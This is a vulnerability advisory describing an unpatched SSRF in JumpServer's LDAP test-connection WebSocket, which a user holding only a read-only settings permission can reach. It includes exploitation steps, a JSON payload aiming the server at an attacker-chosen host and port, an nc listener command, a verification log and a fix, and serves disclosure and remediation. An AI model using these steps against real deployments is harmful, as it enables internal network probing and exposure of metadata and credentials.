# JumpServer — LDAP Test-Connection WebSocket SSRF Gated Only by `settings.view_setting`

## Summary

| Field | Value |
|-------|-------|
| Product | JumpServer (open-source Privileged Access Management / bastion host) |
| Vendor repository | https://github.com/jumpserver/jumpserver |
| Vulnerability type | CWE-918 (Server-Side Request Forgery) + CWE-863 (Incorrect Authorization — under-privileged gate) |
| Component | `apps/settings/ws.py` (`LdapWebsocket`) + `apps/settings/utils/ldap.py` (`LDAPTestUtil`) |
| Affected versions | v3.10.0 (introduced 2023-11-22, commit `6b7119ea`) through **v4.10.16** (latest) |
| Fixed version | Not fixed as of v4.10.16 |
| Privileges required | Low — a custom system role holding only `settings.view_setting` (read-only; not `change_auth`/`change_setting`, not superuser) |
| Verification | Dynamically verified end-to-end on `jumpserver/jms_all:v4.10.16` production ASGI runtime: a non-superuser holding only `settings.view_setting` opened `/ws/ldap/` and forced the server to make a genuine outbound LDAP connection to an attacker-supplied `ldap://host:port`. |

## Vulnerability Description

`LdapWebsocket.connect()` (`apps/settings/ws.py`) authorizes the WebSocket using only `settings.view_setting` — a read-only permission — which is far weaker than the `settings.change_auth` required to modify LDAP configuration through the HTTP settings API. Once connected, a `testing_config` message flows to `run_testing_config` → `get_ldap_config` → `LDAPTestUtil(config).test_config()` → `_test_server_uri()`, which performs `Connection(Server(config.server_uri)).open()` — a **real TCP connection** to the attacker-supplied `AUTH_LDAP_SERVER_URI` (host, port, and scheme fully attacker-controlled). Distinct exception messages for open/closed/non-LDAP ports turn it into a port-scan/service-fingerprint oracle; with a blank password, the test binds using the deployment's real LDAP credentials (credential-exposure risk).

## Impact

A low-privileged, read-only user forces the JumpServer backend to open arbitrary outbound TCP/LDAP connections: reach internal-only services, cloud metadata endpoints (`169.254.169.254`), and localhost; port-scan the internal network via the error oracle; and speak LDAP to the chosen target. In the official `privileged` container the reachable internal surface is broad.

## GitHub Address

https://github.com/jumpserver/jumpserver

## Affected Version Range

v3.10.0 – v4.10.16 (latest). The WebSocket permission gate and the unrestricted `server_uri` are present on the current release.

## CVSS 3.1

**Base score: 7.1 (High)**
`CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:C/C:L/I:N/A:N`

Rationale: network-reachable, low complexity, requires only a low-privilege read-only role, no interaction; enables internal network probing and metadata/credential exposure across the trust boundary (Scope changed, low confidentiality). *(If a blank password causes a bind with the production LDAP credentials against an attacker host, confidentiality impact is higher.)*

## Exploitation Conditions

- The attacker holds a custom system role granting only `settings.view_setting` (verified NOT to have `settings.change_auth`/`settings.change_setting`, not superuser).

## Exploitation Steps

1. Open a WebSocket to `ws://<target>/ws/ldap/?category=ldap`, authenticating via the AccessKey. **Reproduction detail:** the handshake signature must be computed over `request.get_full_path()`, i.e. the `(request-target)` must include the `?category=ldap` query string.
2. The handshake succeeds (HTTP 101) — `connect()` checks only `settings.view_setting`.
3. Send `{"msg_type":"testing_config","AUTH_LDAP_SERVER_URI":"ldap://<attacker host:port>", ...}`.
4. The server makes a real TCP/LDAP connection to the attacker-chosen host:port; the response text discloses the connection outcome, and the attacker's listener receives a genuine LDAP request.

## SINK

`apps/settings/utils/ldap.py` — real outbound connection to the attacker-supplied URI:
```python
def _test_server_uri(self):
    server = Server(self.config.server_uri, ...)        # attacker-controlled host:port:scheme
    conn = Connection(server)
    conn.open()                                         # real TCP connect (SSRF)
```

## SOURCE

The WebSocket message field `AUTH_LDAP_SERVER_URI` (attacker-controlled, no host allow/deny-list), read by `get_ldap_config()` from the client JSON. The under-gated entry is `apps/settings/ws.py` `LdapWebsocket.connect()` (`settings.view_setting` only).

## Call Stack

```
WS /ws/ldap/?category=ldap   (AccessKey signature over the full path)
  └─ WsSignatureAuthMiddleware -> AuthMiddlewareStack -> URLRouter
       └─ LdapWebsocket.connect()          apps/settings/ws.py   (checks only settings.view_setting; accepts)
            └─ receive() -> run_testing_config()                 apps/settings/ws.py
                 └─ get_ldap_config()  (AUTH_LDAP_SERVER_URI from client JSON)
                      └─ LDAPTestUtil(config).test_config()      apps/settings/utils/ldap.py
                           └─ test_server_uri() -> _test_server_uri()  -> Connection(Server(server_uri)).open()   ← SSRF
```

## Dynamic Verification (real instance)

Official `jumpserver/jms_all:v4.10.16`, real ASGI runtime (gunicorn + uvicorn worker). Attacker = user `ldapssrf`, `is_superuser=False`, role `ssrf_viewonly` (only `settings.view_setting`; verified NOT to have `change_auth`/`change_setting`), via AccessKey:

```
WS ws://127.0.0.1:8080/ws/ldap/?category=ldap  -> HTTP 101  "WS CONNECTED"  (connect() gate = view_setting only)
send: {"msg_type":"testing_config","AUTH_LDAP_SERVER_URI":"ldap://127.0.0.1:9999", ...}
LISTENER on :9999 received: b'0;\x02\x01\x02c6\x04\x00...objectClass...subschemaSubentry...'   <-- genuine LDAP root-DSE search from the server
WS response: {"ok": false, "msg": "Error (Invalid LDAP server): ... session terminated by server"}
=> SSRF CONFIRMED: server connected to the attacker-supplied host:port.

Negative control (same low-priv AccessKey, HTTP settings API):
GET /api/v1/settings/setting/?category=ldap  -> 403 permission_denied
=> the WS surface is strictly weaker-gated than the HTTP settings API.
```

## PoC

`poc_08_ldap_websocket_ssrf.py` (standalone; `websocket-client`; signs the full path incl. query). Start a listener (`nc -lvnp 9999`) reachable by the target first.

## Suggested Fix

1. Gate `LdapWebsocket.connect()` on `settings.change_auth` (the same permission the HTTP LDAP config API requires), not the read-only `settings.view_setting`.
2. Validate `AUTH_LDAP_SERVER_URI` against an allowlist / block private, loopback, and link-local ranges before connecting; forbid arbitrary schemes/ports.
